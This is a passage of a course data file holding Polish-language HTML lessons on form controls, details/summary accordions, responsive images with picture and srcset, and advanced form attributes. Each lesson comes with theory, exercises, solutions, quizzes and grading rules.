        { step: 1, title: 'Dodaj listę <select>', description: 'Wewnątrz <select> umieść co najmniej dwie opcje <option value="...">Tekst</option>.' },
        { step: 2, title: 'Dodaj pole <textarea>', description: 'Użyj <textarea rows="3"></textarea> do wpisywania dłuższego tekstu.' },
        { step: 3, title: 'Dodaj zgodę <input type="checkbox">', description: 'Pozwól użytkownikowi zaznaczyć akceptację regulaminu.' },
      ],
      interactiveExercise: {
        id: 'ex-html-13',
        title: 'Rozbuduj formularz o listę <select> oraz pole <textarea>',
        instructions: 'W edytorze mamy formularz kontaktowy. Dopisz wewnątrz niego rozwijaną listę <select> z opcjami <option> oraz wieloliniowe pole <textarea> na wiadomość!',
        task: 'Dodaj w formularzu element <select> (z <option>) oraz element <textarea>.',
        starterCode: {
          html: '<form>\n  <label for="dzial">Wybierz dział:</label>\n  <!-- 👇 DOPISZ PONIŻEJ LISTĘ <select> Z OPCJAMI <option> ORAZ POLE <textarea> -->\n  <!-- Wzór:\n  <select id="dzial">\n    <option value="pomoc">Pomoc techniczna</option>\n    <option value="kurs">Pytanie o kurs</option>\n  </select>\n  <label for="msg">Wiadomość:</label>\n  <textarea id="msg" rows="3" required></textarea>\n  -->\n  <button type="submit">Wyślij</button>\n</form>',
          css: 'form { display: flex; flex-direction: column; gap: 10px; max-width: 340px; padding: 18px; background: #f8fafc; border: 1px solid #cbd5e1; border-radius: 12px; font-family: sans-serif; }\nlabel { font-size: 0.85rem; font-weight: bold; color: #334155; }\nselect, textarea, button { padding: 8px 10px; border-radius: 8px; border: 1px solid #94a3b8; font-family: inherit; }\nbutton { background: #4f46e5; color: white; border: none; font-weight: bold; cursor: pointer; }',
          js: 'console.log("Zaawansowany formularz HTML5 gotowy!");',
        },
        solutionCode: {
          html: '<form>\n  <label for="dzial">Wybierz dział:</label>\n  <select id="dzial">\n    <option value="pomoc">Pomoc techniczna</option>\n    <option value="kurs">Pytanie o kurs</option>\n  </select>\n  <label for="msg">Wiadomość:</label>\n  <textarea id="msg" rows="3" required></textarea>\n  <button type="submit">Wyślij</button>\n</form>',
          css: 'form { display: flex; flex-direction: column; gap: 10px; max-width: 340px; padding: 18px; background: #f8fafc; border: 1px solid #cbd5e1; border-radius: 12px; font-family: sans-serif; }\nlabel { font-size: 0.85rem; font-weight: bold; color: #334155; }\nselect, textarea, button { padding: 8px 10px; border-radius: 8px; border: 1px solid #94a3b8; font-family: inherit; }\nbutton { background: #4f46e5; color: white; border: none; font-weight: bold; cursor: pointer; }',
          js: 'console.log("Zaawansowany formularz HTML5 gotowy!");',
        },
        hints: [
          'Dodaj listę: <select id="dzial"><option value="pomoc">Pomoc techniczna</option></select>',
          'Dodaj pod spodem wieloliniowe pole: <textarea id="msg" rows="3" required></textarea>',
          'Kliknij „Sprawdź kod”!',
        ],
        rules: [
          { id: 'r1', description: 'Dodano rozwijaną listę <select>', ruleType: 'html_tag_exists', target: 'select' },
          { id: 'r2', description: 'Lista zawiera opcję <option>', ruleType: 'html_tag_exists', target: 'option' },
          { id: 'r3', description: 'Dodano wieloliniowe pole <textarea>', ruleType: 'html_tag_exists', target: 'textarea' },
        ],
      },
      independentTask: {
        title: 'Dodaj pole wyboru zgody (checkbox)',
        instructions: 'Nad przyciskiem Wyślij dopisz <label><input type="checkbox" required /> Akceptuję regulamin</label>.',
        expectedOutcome: 'Formularz wymaga zaznaczenia pola wyboru przed wysłaniem.',
        starterHint: 'Umieść <input type="checkbox" required /> wewnątrz znacznika <label>.',
      },
      quiz: [
        {
          id: 'q-h13-1',
          question: 'Którego znacznika użyjesz, aby stworzyć duże, wieloliniowe pole do wpisania dłuższej wiadomości w formularzu kontaktowym?',
          options: [
            'Znacznika <textarea>...</textarea>',
            'Znacznika <select>',
            'Znacznika <input type="checkbox">',
            'Znacznika <img>',
          ],
          correctAnswer: 0,
          explanation: '<textarea> pozwala wpisywać wiele akapitów tekstu, a jego wysokość określamy atrybutem rows.',
        },
        {
          id: 'q-h13-2',
          question: 'Co musi łączyć kilka okrągłych pól <input type="radio">, aby zaznaczenie jednego automatycznie odznaczało pozostałe?',
          options: [
            'Taka sama wartość atrybutu name="..." (np. name="platnosc")',
            'Taki sam atrybut id="..."',
            'Taki sam kolor tła w CSS',
            'Umieszczenie ich w tabeli <table>',
          ],
          correctAnswer: 0,
          explanation: 'Wspólny atrybut name (np. name="plan") grupuje przyciski radiowe tak, że użytkownik może wybrać tylko jedną odpowiedź z grupy.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Próba zapisania domyślnego tekstu w <textarea> za pomocą atrybutu value="..."',
          whyItHappens: 'W zwykłym <input> używamy value="...", jednak <textarea> działa inaczej.',
          howToFix: 'Znacznik <textarea> posiada otwarcie i zamknięcie — tekst lub podpowiedź placeholder umieszczamy odpowiednio pomiędzy <textarea>Tekst</textarea> lub w placeholder="...".',
          badCode: '<textarea value="Domyślna wiadomość" />',
          goodCode: '<textarea placeholder="Wpisz wiadomość..."></textarea>',
        },
      ],
      practicalTask: {
        title: 'Dodaj trzecią opcję do listy <select>',
        brief: 'Dopisz trzeci wiersz <option value="faktura">Pytanie o fakturę</option> i rozwiń listę w podglądzie na żywo.',
        steps: ['Dodaj nowy <option> wewnątrz <select>', 'Kliknij listę rozwijaną w okienku podglądu'],
        deliverable: 'Interaktywna lista rozwijana z 3 pozycjami.',
      },
      completionCriteria: ['Zastosowanie <select>, <option> oraz <textarea>', 'Zaliczenie quizu'],
    },
    {
      id: 'html-14',
      moduleId: 2,
      moduleTitle: 'Podstawy HTML — Tworzenie Pierwszych Stron od Zera',
      title: 'Natywne komponenty interaktywne HTML5: Akordeony FAQ (<details>, <summary>), <dialog> i <iframe>',
      slug: 'natywne-komponenty-html5-details-summary-dialog-iframe',
      durationMinutes: 20,
      xpReward: 75,
      order: 13,
      summary: 'Odkryj potęgę nowoczesnego HTML5 bez pisania ani jednej linijki JavaScriptu: rozwijane pytania i odpowiedzi (<details> oraz <summary>), natywne okienka modalne (<dialog>) oraz bezpieczne osadzanie map i filmów (<iframe>).',
      objectives: [
        'Budować rozwijane sekcje FAQ (akordeony) za pomocą samych znaczników <details> i <summary>',
        'Poznać natywny znacznik okna modalnego <dialog> wprowadzony w nowoczesnym HTML5',
        'Bezpiecznie osadzać zewnętrzne mapy lub wideo za pomocą <iframe loading="lazy" title="...">',
      ],
      prerequisites: ['Lekcja 12: Multimedia na stronie (video, audio, SVG)'],
      theoryMarkdown: `Wielu początkujących programistów zakłada, że nawet najprostsza sekcja FAQ z rozwijanymi pytaniami albo wyskakujące okienko modalne wymagają natychmiast dołączania ciężkich bibliotek JavaScript. Tymczasem nowoczesny standard **HTML5** dostarcza gotowe, w pełni dostępne elementy interaktywne wbudowane bezpośrednio w każdą przeglądarkę!

**1. Natywny akordeon FAQ bez JavaScriptu (\`<details>\` i \`<summary>\`):**
Połączenie \`<details>\` oraz \`<summary>\` tworzy interaktywną zakładkę, która sama obsługuje kliknięcia myszką, obsługę klawiatury (Spacja / Enter) oraz atrybuty dostępności dla czytników ekranu:
- **\`<details>\`**: cały blok pojedynczego pytania; domyślnie jest zwinięty, a dodanie atrybutu logicznego \`open\` (\`<details open>\`) sprawia, że pytanie otwiera się automatycznie po załadowaniu strony.
- **\`<summary>\`**: musi być **pierwszym dzieckiem** wewnątrz \`<details>\` — stanowi klikalny nagłówek z trójkątną strzałką, pod którym umieszczamy treść odpowiedzi (\`<p>\`, listę lub kod).
\`\`\`html
<details>
  <summary>Czy potrzebuję wcześniejszego doświadczenia w IT?</summary>
  <p>Nie! Kurs prowadzi Cię krok po kroku od zupełnych podstaw.</p>
</details>
\`\`\`

**2. Natywne okno modalne (\`<dialog>\`):**
Znacznik **\`<dialog>\`** wprowadzony w HTML5 eliminuje typowe błędy ręcznie pisanych okienek popup. Otwarty metodą \`.showModal()\` automatycznie wyświetla półprzezroczyste tło (pseudoelement CSS \`::backdrop\`), blokuje kliknięcia w resztę strony pod spodem (*Top Layer*) oraz zamyka się po naciśnięciu klawisza \`Esc\`.

**3. Bezpieczne osadzanie map, filmów i widgetów (\`<iframe>\`):**
Znacznik **\`<iframe>\`** tworzy na Twojej stronie wydzieloną ramkę ładującą zewnętrzny dokument (np. mapę dojazdu Google Maps lub odtwarzacz YouTube). Zawsze pamiętaj o trzech dobrych praktykach: dodaj opisowy atrybut \`title="..."\` (wymóg dostępności WCAG), ustaw \`loading="lazy"\`, aby ciężka ramka nie opóźniała startu strony, oraz przy zewnętrznych widgetach ogranicz uprawnienia atrybutem \`sandbox\`.`,
      codeExamples: [
        {
          title: 'Sekcja Najczęściej Zadawanych Pytań (FAQ) zbudowana na <details> i <summary>',
          language: 'html',
          code: `<section>
  <h2>Najczęstsze pytania (FAQ)</h2>

  <details open>
    <summary>Jak długo trwa nauka HTML5?</summary>
    <p>Podstawy opanujesz już w pierwszy weekend praktycznych ćwiczeń!</p>
  </details>

  <details>
    <summary>Czy moje postępy są zapisywane?</summary>
    <p>Tak, każde ukończone zadanie dodaje punkty XP do Twojego profilu.</p>
  </details>
</section>`,
          explanation: 'Kliknięcie w dowolny wiersz <summary> natychmiast rozwija lub zwija ukryty pod nim akapit <p> — bez ani jednej linijki JavaScriptu!',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Otwórz kontener <details>', description: 'Każde rozwijane pytanie umieść w osobnym znaczniku <details>.' },
        { step: 2, title: 'Dodaj pytanie w <summary>', description: 'Pierwszym elementem wewnątrz <details> musi być <summary>Treść pytania</summary>.' },
        { step: 3, title: 'Wpisz odpowiedź poniżej', description: 'Pod </summary> dodaj akapit <p> z odpowiedzią, która pojawi się po kliknięciu.' },
      ],
      interactiveExercise: {
        id: 'ex-html-14',
        title: 'Stwórz rozwijane pytanie FAQ za pomocą <details> i <summary>',
        instructions: 'W edytorze mamy już jedno pytanie FAQ. Dopisz poniżej drugi blok <details> zawierający nagłówek <summary> oraz akapit <p> z odpowiedzią, a następnie kliknij go w podglądzie na żywo!',
        task: 'Dodaj w kodzie znacznik <details> zawierający w środku <summary> oraz <p>.',
        starterCode: {
          html: '<h2>Pytania i odpowiedzi (FAQ)</h2>\n\n<!-- 👇 DOPISZ PONIŻEJ ROZWIJANY BLOK <details> Z <summary> ORAZ <p> -->\n<!-- Wzór:\n<details>\n  <summary>Jak działa znacznik details?</summary>\n  <p>Po kliknięciu rozwija ukrytą treść bez użycia JavaScriptu!</p>\n</details>\n-->\n',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; color: #1e293b; }\ndetails { background: #f8fafc; border: 1px solid #cbd5e1; border-radius: 10px; padding: 12px 16px; margin-bottom: 10px; }\nsummary { font-weight: bold; cursor: pointer; color: #312e81; }\ndetails p { margin: 10px 0 0 0; color: #475569; line-height: 1.5; }',
          js: 'console.log("Interaktywny akordeon HTML5 gotowy!");',
        },
        solutionCode: {
          html: '<h2>Pytania i odpowiedzi (FAQ)</h2>\n\n<details>\n  <summary>Jak działa znacznik details?</summary>\n  <p>Po kliknięciu rozwija ukrytą treść bez użycia JavaScriptu!</p>\n</details>',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; color: #1e293b; }\ndetails { background: #f8fafc; border: 1px solid #cbd5e1; border-radius: 10px; padding: 12px 16px; margin-bottom: 10px; }\nsummary { font-weight: bold; cursor: pointer; color: #312e81; }\ndetails p { margin: 10px 0 0 0; color: #475569; line-height: 1.5; }',
          js: 'console.log("Interaktywny akordeon HTML5 gotowy!");',
        },
        hints: [
          'Wpisz: <details><summary>Jak działa znacznik details?</summary><p>Po kliknięciu rozwija ukrytą treść!</p></details>',
          'Kliknij utworzone pytanie w okienku podglądu po prawej stronie, aby zobaczyć jak się rozwija!',
          'Kliknij „Sprawdź kod”!',
        ],
        rules: [
          { id: 'r1', description: 'Użyto kontenera akordeonu <details>', ruleType: 'html_tag_exists', target: 'details' },
          { id: 'r2', description: 'Dodano klikalny nagłówek <summary>', ruleType: 'html_tag_exists', target: 'summary' },
          { id: 'r3', description: 'Dodano treść odpowiedzi w akapicie <p>', ruleType: 'html_tag_exists', target: 'p' },
        ],
      },
      independentTask: {
        title: 'Spraw, aby pytanie było domyślnie rozwinięte',
        instructions: 'Dopisz do otwierającego znacznika <details> atrybut open (czyli <details open>) i zobacz efekt w podglądzie.',
        expectedOutcome: 'Sekcja FAQ wyświetla się od razu rozwinięta po wczytaniu strony.',
        starterHint: 'Wpisz <details open>.',
      },
      quiz: [
        {
          id: 'q-h14-1',
          question: 'Jaka para znaczników HTML5 pozwala stworzyć rozwijany akordeon (np. sekcję FAQ) bez pisania kodu w JavaScript?',
          options: [
            '<details> oraz umieszczony w jego wnętrzu <summary>',
            '<div> oraz <span>',
            '<table> oraz <tr>',
            '<head> oraz <meta>',
          ],
          correctAnswer: 0,
          explanation: '<details> tworzy zwijalny kontener, a <summary> stanowi jego widoczny, klikalny tytuł.',
        },
        {
          id: 'q-h14-2',
          question: 'Dlaczego do ramki <iframe src="..."> zawsze warto dodać atrybut title="..."?',
          options: [
            'Aby użytkownicy czytników ekranu wiedzieli, co znajduje się wewnątrz osadzonej ramki (np. "Mapa dojazdu")',
            'Aby zmienić adres URL strony',
            'Aby wyłączyć połączenie z internetem',
            'Atrybut title jest zabroniony na znaczniku iframe',
          ],
          correctAnswer: 0,
          explanation: 'Zgodnie z wytycznymi dostępności WCAG każdy element <iframe> musi posiadać opisowy atrybut title.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Umieszczanie nagłówka pytania poza znacznikiem <details> zamiast w <summary>',
          whyItHappens: 'Niezrozumienie, że <summary> musi być pierwszym bezpośrednim dzieckiem wewnątrz <details>.',
          howToFix: 'Zawsze wkładaj <summary>Pytanie</summary> jako pierwszą linijkę zaraz po otwarciu <details>.',
          badCode: '<summary>Pytanie</summary>\n<details><p>Odpowiedź</p></details>',
          goodCode: '<details>\n  <summary>Pytanie</summary>\n  <p>Odpowiedź</p>\n</details>',
        },
      ],
      practicalTask: {
        title: 'Przetestuj rozwijanie i zwijanie w podglądzie',
        brief: 'Kliknij kilkukrotnie w nagłówek <summary> w prawym oknie podglądu — działa również po naciśnięciu Spacji lub Entera na klawiaturze!',
        steps: ['Dodaj <details> i <summary>', 'Kliknij w pytanie w podglądzie na żywo'],
        deliverable: 'W pełni dostępny, natywny akordeon FAQ.',
      },
      completionCriteria: ['Stworzenie akordeonu <details> i <summary>', 'Zaliczenie quizu'],
    },
    {
      id: 'html-15',
      moduleId: 2,
      moduleTitle: 'HTML5 od Podstaw do Poziomu Zaawansowanego',
      title: 'Zaawansowany HTML: Obrazy responsywne (<picture>, srcset, sizes) i wydajność LCP (fetchpriority)',
      slug: 'zaawansowany-html-obrazy-responsywne-picture-srcset-lcp',
      durationMinutes: 25,
      xpReward: 90,
      order: 15,
      summary: 'Naucz się serwować obrazy nowej generacji (AVIF, WebP) i dopasowywać ich rozmiar do ekranu za pomocą <picture>, <source>, srcset, sizes oraz priorytetu fetchpriority="high".',
      objectives: [
        'Dostarczać nowoczesne formaty AVIF i WebP z bezpiecznym fallbackiem dzięki <picture> i <source>',
        'Dobierzać rozdzielczość obrazu do szerokości ekranu przez atrybuty srcset oraz sizes',
        'Przyspieszać wskaźnik Core Web Vitals (LCP i CLS) używając width, height oraz fetchpriority="high"',
      ],
      prerequisites: ['Lekcja 14: Dostępność stron (WCAG) i widoczność w wyszukiwarce Google (Podstawy SEO)'],
      theoryMarkdown: `W profesjonalnych aplikacjach webowych pojedynczy znacznik \`<img src="hero.jpg">\` to za mało. Wysyłanie ważącego 2 MB zdjęcia 4K na smartfon z ekranem 390 px marnuje pakiet danych użytkownika i drastycznie pogarsza wynik **Core Web Vitals (LCP — Largest Contentful Paint)**, co bezpośrednio obniża pozycję strony w Google.

**1. Art direction i nowoczesne formaty (\`<picture>\` oraz \`<source>\`):**
Znacznik **\`<picture>\`** jest kontenerem decyzyjnym. Przeglądarka czyta jego dzieci \`<source>\` od góry do dołu i wybiera **pierwsze dopasowanie**, które obsługuje (np. lekki format \`image/avif\` lub \`image/webp\`, albo inny kadr zdjęcia dla ekranu \`media="(min-width: 768px)"\`). Na samym końcu zawsze musi znaleźć się zwykły znacznik \`<img>\` — to on faktycznie renderuje grafikę i przechowuje atrybut \`alt\`:
\`\`\`html
<picture>
  <source srcset="/img/hero.avif" type="image/avif" />
  <source srcset="/img/hero.webp" type="image/webp" />
  <img src="/img/hero.jpg" alt="Studio programistyczne" width="1200" height="630" fetchpriority="high" />
</picture>
\`\`\`

**2. Dobór rozdzielczości (\`srcset\` i \`sizes\`):**
Zamiast zgadywać szerokość ekranu w JavaScript, podajesz przeglądarce listę gotowych rozmiarów pliku z deskryptorem szerokości \`w\` (np. \`400w\`, \`800w\`, \`1200w\`) oraz podpowiedź \`sizes\` mówiącą, ile miejsca obrazek zajmie w układzie strony:
- \`srcset="card-400.webp 400w, card-800.webp 800w"\` — przeglądarka sama mnoży szerokość przez gęstość ekranu (np. Retina 2x) i pobiera najmniejszy wystarczająco ostry plik.
- \`sizes="(max-width: 600px) 100vw, 50vw"\` — na telefonie zdjęcie ma 100% szerokości ekranu, a na desktopie połowę.

**3. Optymalizacja LCP i eliminacja przesunięć układu (CLS):**
- **Nigdy nie dawaj \`loading="lazy"\` na głównym zdjęciu Hero** widocznym od razu po otwarciu strony — to sztucznie opóźnia LCP! Zamiast tego użyj **\`fetchpriority="high"\`** oraz **\`decoding="async"\`**.
- **Zawsze podawaj \`width\` i \`height\`** (proporcje zdjęcia), dzięki czemu przeglądarka rezerwuje miejsce zanim plik się pobierze i eliminuje skakanie strony (CLS = 0).`,
      codeExamples: [
        {
          title: 'Produkcyjny obraz Hero z <picture>, WebP, srcset i fetchpriority="high"',
          language: 'html',
          code: `<picture>
  <source
    media="(min-width: 800px)"
    srcset="https://placehold.co/1200x500/0f172a/38bdf8.webp?text=Hero+Desktop 1200w"
    type="image/webp"
  />
  <img
    src="https://placehold.co/600x400/0f172a/38bdf8.png?text=Hero+Mobile"
    alt="Stanowisko pracy Full Stack Developera"
    width="1200"
    height="500"
    fetchpriority="high"
  />
</picture>`,
          explanation: 'Na ekranach >= 800 px przeglądarka z obsługą WebP pobiera szeroki wariant, a starsze przeglądarki lub telefony bezpiecznie korzystają z <img> z priorytetem fetchpriority="high".',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Otwórz kontener <picture>', description: 'Zapakuj źródła grafiki w znacznik <picture>...</picture>.' },
        { step: 2, title: 'Dodaj <source> z srcset i type', description: 'Wstaw element <source srcset="..." type="image/webp" /> przed obrazkiem zapasowym.' },
        { step: 3, title: 'Skonfiguruj <img> pod LCP', description: 'Dodaj fallbackowy <img> z opisowym alt, wymiarami oraz fetchpriority="high".' },
      ],
      interactiveExercise: {
        id: 'ex-html-15',
        title: 'Zbuduj responsywny obraz Hero w <picture> z priorytetem LCP',
        instructions: 'W edytorze zastąp komentarz kompletnym blokiem <picture> zawierającym <source srcset="..." type="image/webp" /> oraz element <img> z atrybutami alt i fetchpriority="high".',
        task: 'Dodaj znacznik <picture>, w środku <source> z atrybutem srcset oraz <img> z atrybutem fetchpriority="high".',
        starterCode: {
          html: '<section class="hero">\n  <h1>Szybka strona internetowa</h1>\n  <!-- 👇 DODAJ PONIŻEJ <picture> Z <source srcset="..."> ORAZ <img fetchpriority="high"> -->\n</section>\n',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; background: #0f172a; color: #f8fafc; }\n.hero { max-width: 680px; margin: 0 auto; }\nimg { width: 100%; height: auto; border-radius: 14px; border: 1px solid #334155; display: block; }',
          js: 'console.log("Sprawdzam konfigurację obrazu responsywnego...");',
        },
        solutionCode: {
          html: '<section class="hero">\n  <h1>Szybka strona internetowa</h1>\n  <picture>\n    <source srcset="https://placehold.co/900x420/1e293b/38bdf8.webp?text=WebP+Hero 900w" type="image/webp" />\n    <img src="https://placehold.co/900x420/1e293b/38bdf8.png?text=Fallback+Hero" alt="Baner kursu Full Stack" width="900" height="420" fetchpriority="high" />\n  </picture>\n</section>',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; background: #0f172a; color: #f8fafc; }\n.hero { max-width: 680px; margin: 0 auto; }\nimg { width: 100%; height: auto; border-radius: 14px; border: 1px solid #334155; display: block; }',
          js: 'console.log("Sprawdzam konfigurację obrazu responsywnego...");',
        },
        hints: [
          'Zacznij od <picture> i umieść wewnątrz najpierw <source srcset="..." type="image/webp" />.',
          'Jako ostatni element w <picture> wstaw <img src="..." alt="..." width="900" height="420" fetchpriority="high" />.',
          'Kliknij „Sprawdź kod”, aby zweryfikować wszystkie reguły LCP.',
        ],
        rules: [
          { id: 'r1', description: 'Użyto kontenera obrazów responsywnych <picture>', ruleType: 'html_tag_exists', target: 'picture' },
          { id: 'r2', description: 'Dodano wariant źródła <source>', ruleType: 'html_tag_exists', target: 'source' },
          { id: 'r3', description: 'Skonfigurowano atrybut srcset', ruleType: 'html_attr_exists', target: 'srcset' },
          { id: 'r4', description: 'Ustawiono priorytet ładowania fetchpriority="high"', ruleType: 'html_attr_exists', target: 'fetchpriority', param: 'high' },
        ],
      },
      independentTask: {
        title: 'Dodaj drugie źródło <source> dla formatu AVIF',
        instructions: 'Nad źródłem WebP dopisz jeszcze jedną linijkę <source srcset="..." type="image/avif" />, aby nowoczesne przeglądarki wybierały najlżejszy format AVIF.',
        expectedOutcome: 'Przeglądarka testuje kolejno AVIF -> WebP -> PNG/JPG.',
        starterHint: 'Umieść <source type="image/avif"> jako pierwsze dziecko <picture>.',
      },
      quiz: [
        {
          id: 'q-h15-1',
          question: 'Dlaczego w elemencie <picture> zawsze umieszczamy na końcu standardowy znacznik <img>?',
          options: [
            'Element <img> faktycznie wyświetla obraz, dostarcza atrybut alt i stanowi bezpieczny fallback dla starszych przeglądarek',
            'Bez <img> przeglądarka ignoruje arkusz stylów CSS',
            'Element <picture> wymaga minimum dwóch osobnych obrazków na ekranie',
            'Służy wyłącznie do ładowania ikon SVG',
          ],
          correctAnswer: 0,
          explanation: '<picture> sam w sobie nic nie rysuje — tylko przekazuje wybrane źródło z <source> do wewnętrznego elementu <img>.',
        },
        {
          id: 'q-h15-2',
          question: 'Jak najlepiej zoptymalizować główne zdjęcie Hero widoczne od razu po otwarciu strony (element LCP)?',
          options: [
            'Nadać atrybuty width, height oraz fetchpriority="high" (i unikać loading="lazy")',
            'Zawsze dodać loading="lazy" na samym górnym banerze',
            'Usunąć atrybuty width i height, aby przeglądarka sama zgadywała rozmiar',
            'Osadzić zdjęcie wewnątrz ukrytego elementu <iframe>',
          ],
          correctAnswer: 0,
          explanation: 'loading="lazy" opóźnia pobieranie głównego obrazu Hero i psuje LCP, podczas gdy fetchpriority="high" sygnalizuje najwyższy priorytet sieciowy.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Dodawanie loading="lazy" do głównego zdjęcia Hero nad linią zgięcia',
          whyItHappens: 'Kopiowanie tego samego atrybutu leniwego ładowania na wszystkie obrazy na stronie bez wyjątku.',
          howToFix: 'Na obrazie Hero używaj fetchpriority="high", a loading="lazy" zostaw wyłącznie dla zdjęć niżej na stronie.',
          badCode: '<img src="hero.webp" alt="Baner" loading="lazy" />',
          goodCode: '<img src="hero.webp" alt="Baner" width="1200" height="630" fetchpriority="high" />',
        },
      ],
      practicalTask: {
        title: 'Zbuduj kontener <picture> dla banera głównego',
        brief: 'Połącz nowoczesny format WebP w <source> z fallbackiem <img> i priorytetem fetchpriority="high".',
        steps: ['Dodaj <picture> i <source srcset="..." type="image/webp">', 'Dodaj <img> z alt, width, height i fetchpriority="high"'],
        deliverable: 'Zoptymalizowany komponent obrazu Hero gotowy pod wysokie wyniki Lighthouse.',
      },
      completionCriteria: ['Poprawne użycie <picture>, <source> i srcset', 'Ustawienie fetchpriority="high" i zaliczenie quizu'],
    },
    {
      id: 'html-16',
      moduleId: 2,
      moduleTitle: 'HTML5 od Podstaw do Poziomu Zaawansowanego',
      title: 'Zaawansowane formularze: <datalist>, <output>, pattern, inputmode i autocomplete',
      slug: 'zaawansowane-formularze-html5-datalist-output-pattern-inputmode',
      durationMinutes: 25,
      xpReward: 95,
      order: 16,
      summary: 'Twórz formularze na poziomie seniora bez ciężkich bibliotek: autouzupełnianie <datalist>, walidacja regex (pattern), mobilne klawiatury (inputmode), autofill (autocomplete) oraz pole wyniku <output>.',
      objectives: [
        'Łączyć pole <input list="..."> z listą podpowiedzi <datalist> zachowując możliwość wpisania własnej wartości',
        'Wymuszać format danych (np. kod pocztowy) przez atrybut pattern oraz dopasowywać klawiaturę na telefonie przez inputmode',
        'Prezentować obliczone wartości formularza semantycznie w elemencie <output> i ułatwiać autouzupełnianie przez autocomplete',
      ],
      prerequisites: ['Lekcja 15: Zaawansowany HTML: Obrazy responsywne (<picture>, srcset, sizes) i wydajność LCP'],
      theoryMarkdown: `Formularze to serce aplikacji biznesowych — rejestracji, koszyków zakupowych i paneli administracyjnych. Zanim sięgniesz po zewnętrzne komponenty JavaScript, sprawdź jak wiele potrafi natywny, **zaawansowany HTML5**.

**1. Natywne podpowiedzi wpisywania (\`<datalist>\`):**
W przeciwieństwie do sztywnego \`<select>\`, para \`<input list="cities">\` + \`<datalist id="cities">\` daje użytkownikowi wygodną wyszukiwarkę podpowiedzi, ale nadal pozwala wpisać dowolną własną wartość. Przeglądarka sama filtruje pasujące \`<option>\` podczas pisania!
\`\`\`html
<label for="city">Miasto</label>
<input id="city" name="city" list="cities" autocomplete="address-level2" />
<datalist id="cities">
  <option value="Warszawa"></option>
  <option value="Kraków"></option>
  <option value="Gdańsk"></option>
</datalist>
\`\`\`

**2. Walidacja wzorcem (\`pattern\`), mobilna klawiatura (\`inputmode\`) i \`autocomplete\`:**
- **\`pattern="[0-9]{2}-[0-9]{3}"\`** — sprawdza wpisany tekst wyrażeniem regularnym przed wysłaniem formularza; atrybut \`title\` podpowiada wymagany format.
- **\`inputmode="numeric"\`** (lub \`"decimal"\`, \`"email"\`, \`"tel"\`) — nie zmienia typu pola na uciążliwy \`type="number"\` (bez niechcianych strzałek góra/dół), lecz otwiera na smartfonie dużą klawiaturę numeryczną!
- **\`autocomplete="postal-code"\`**, \`"email"\`, \`"given-name"\`, \`"one-time-code"\` — pozwala menedżerom haseł i przeglądarkom wypełnić formularz jednym tapnięciem (oraz podpowiada kod SMS 2FA!).

**3. Semantyczny wynik obliczeń (\`<output>\`) i grupowanie (\`<fieldset>\` / \`<legend>\`):**
Gdy formularz wylicza na żywo cenę, rabat lub wartość suwaka, zamiast zwykłego \`<span>\` użyj **\`<output name="total" for="qty price">\`**. Czytniki ekranu rozpoznają \`<output>\` jako region \`role="status"\` i potrafią ogłaszać aktualizacje bez przerywania wpisywania.
Dłuższe formularze zawsze dziel na logiczne sekcje (np. dane dostawy i metoda płatności) za pomocą **\`<fieldset>\`** oraz opisowego **\`<legend>\`** — w razie potrzeby pojedynczy atrybut \`<fieldset disabled>\` błyskawicznie blokuje całą grupę pól jednym kliknięciem. Ponadto natywne atrybuty \`required\`, \`minlength\` i \`pattern\` współpracują z pseudoklasą CSS \`:user-invalid\` oraz metodą \`form.checkValidity()\`, dając natychmiastowy feedback bez zewnętrznych walidatorów.`,
      codeExamples: [
        {
          title: 'Formularz z <datalist>, pattern, inputmode oraz <output>',
          language: 'html',
          code: `<form>
  <label for="stack">Główna technologia</label>
  <input id="stack" name="stack" list="stack-list" autocomplete="off" required />
  <datalist id="stack-list">
    <option value="TypeScript"></option>
    <option value="React"></option>
    <option value="Node.js"></option>
  </datalist>

  <label for="zip">Kod pocztowy</label>
  <input id="zip" name="zip" inputmode="numeric" pattern="[0-9]{2}-[0-9]{3}" title="Format: 00-001" autocomplete="postal-code" required />

  <p>Szacowany koszt: <output id="total">199 PLN</output></p>
</form>`,
          explanation: 'Atrybut list łączy input z <datalist>, inputmode="numeric" uruchamia klawiaturę cyfrową na mobile, pattern pilnuje formatu, a <output> semantycznie pokazuje wynik.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Powiąż input z <datalist>', description: 'Nadaj polu atrybut list="tech-options" i utwórz <datalist id="tech-options"> z elementami <option>.' },
        { step: 2, title: 'Dodaj pattern i inputmode', description: 'W polu kodu pocztowego dodaj pattern="[0-9]{2}-[0-9]{3}" oraz inputmode="numeric".' },
        { step: 3, title: 'Dodaj element <output>', description: 'Wyświetl podsumowanie kalkulacji w znaczniku <output>.' },
      ],
      interactiveExercise: {
        id: 'ex-html-16',
        title: 'Zbuduj formularz z <datalist>, pattern, inputmode i <output>',
        instructions: 'Uzupełnij formularz w edytorze: dodaj listę podpowiedzi <datalist> podpiętą do pola input, dopisz do pola kodu pocztowego atrybuty inputmode="numeric" i pattern="[0-9]{2}-[0-9]{3}" oraz umieść wynik w znaczniku <output>.',
        task: 'Dodaj w formularzu <datalist>, atrybuty inputmode="numeric" oraz pattern, a także znacznik <output>.',
        starterCode: {
          html: '<form class="card">\n  <label for="city">Miasto dostawy</label>\n  <input id="city" name="city" placeholder="Wpisz lub wybierz..." />\n\n  <label for="zip">Kod pocztowy (00-001)</label>\n  <input id="zip" name="zip" placeholder="00-001" required />\n\n  <!-- 👇 DODAJ <datalist> ORAZ <output> I ATRYBUTY inputmode / pattern -->\n</form>\n',
          css: 'body { font-family: system-ui, sans-serif; padding: 20px; background: #0f172a; color: #f8fafc; }\n.card { max-width: 460px; display: grid; gap: 10px; background: #1e293b; padding: 20px; border-radius: 14px; }\ninput { padding: 10px 12px; border-radius: 8px; border: 1px solid #475569; background: #0f172a; color: #fff; }\noutput { font-weight: 700; color: #38bdf8; }',
          js: 'console.log("Waliduję zaawansowany formularz HTML5...");',
        },
        solutionCode: {
